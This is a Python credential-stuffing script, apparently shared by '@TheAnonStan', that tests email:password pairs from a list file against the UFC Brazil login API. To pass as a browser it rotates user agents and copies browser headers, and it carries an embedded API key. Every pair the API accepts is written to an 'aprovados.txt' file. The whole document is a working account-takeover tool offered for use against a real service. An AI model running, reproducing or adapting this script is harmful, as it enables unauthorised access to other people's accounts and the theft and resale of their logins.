import requests
import json
import time
import random
from colorama import Fore, Style, init
from pyfiglet import Figlet

init(autoreset=True)

fig = Figlet(font='slant')
print(Fore.MAGENTA + fig.renderText('UFC CHECKER LOGINS'))

print(Fore.CYAN + Style.BRIGHT + "═" * 60)
print(Fore.LIGHTYELLOW_EX + "              CHECKER UFC  ")
print(Fore.LIGHTGREEN_EX + "             Desenvolvido por: @TheAnonStan")
print(Fore.CYAN + Style.BRIGHT + "═" * 60 + "\n")

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPad; CPU OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; rv:120.0) Gecko/20100101 Firefox/120.0",
    "Mozilla/5.0 (Linux; U; Android 12; en-us; SM-A705FN) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Mobile Safari/537.36"
]

url = "https://dce-frontoffice.imggaming.com/api/v2/login"

with open("lista.txt", "r") as file:
    for line in file:
        line = line.strip()
        if not line or ":" not in line:
            continue

        email, senha = line.split(":", 1)
        payload = {
            "id": email,
            "secret": senha
        }

        headers = {
            "accept": "application/json",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7",
            "app": "dice-id",
            "content-type": "application/json",
            "origin": "https://www.ufc.com.br",
            "referer": "https://www.ufc.com.br/",
            "realm": "dce.ufcbrazil",
            "sec-ch-ua": '"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "cross-site",
            "user-agent": random.choice(user_agents),
            "x-api-key": "58515906-d4d7-4028-a66d-c4b5114a2804"
        }

        try:
            response = requests.post(url, headers=headers, data=json.dumps(payload))
            status = response.status_code
            if status == 201:
                print(Fore.GREEN + f"✔ APROVADO → {email}:{senha}  →  @TheAnonStan")
                with open('aprovados.txt', 'a') as f:
                    f.write(f"{email}:{senha}\n")
            else:
                print(Fore.RED + f"❌ REPROVADO → {email}:{senha} → @TheAnonStan | Status: {status}")
                print(Fore.LIGHTRED_EX + "Resposta:", response.text)
        except Exception as e:
            print(Fore.RED + f"❌ ERRO → {email}:{senha} | {str(e)}")

        time.sleep(1)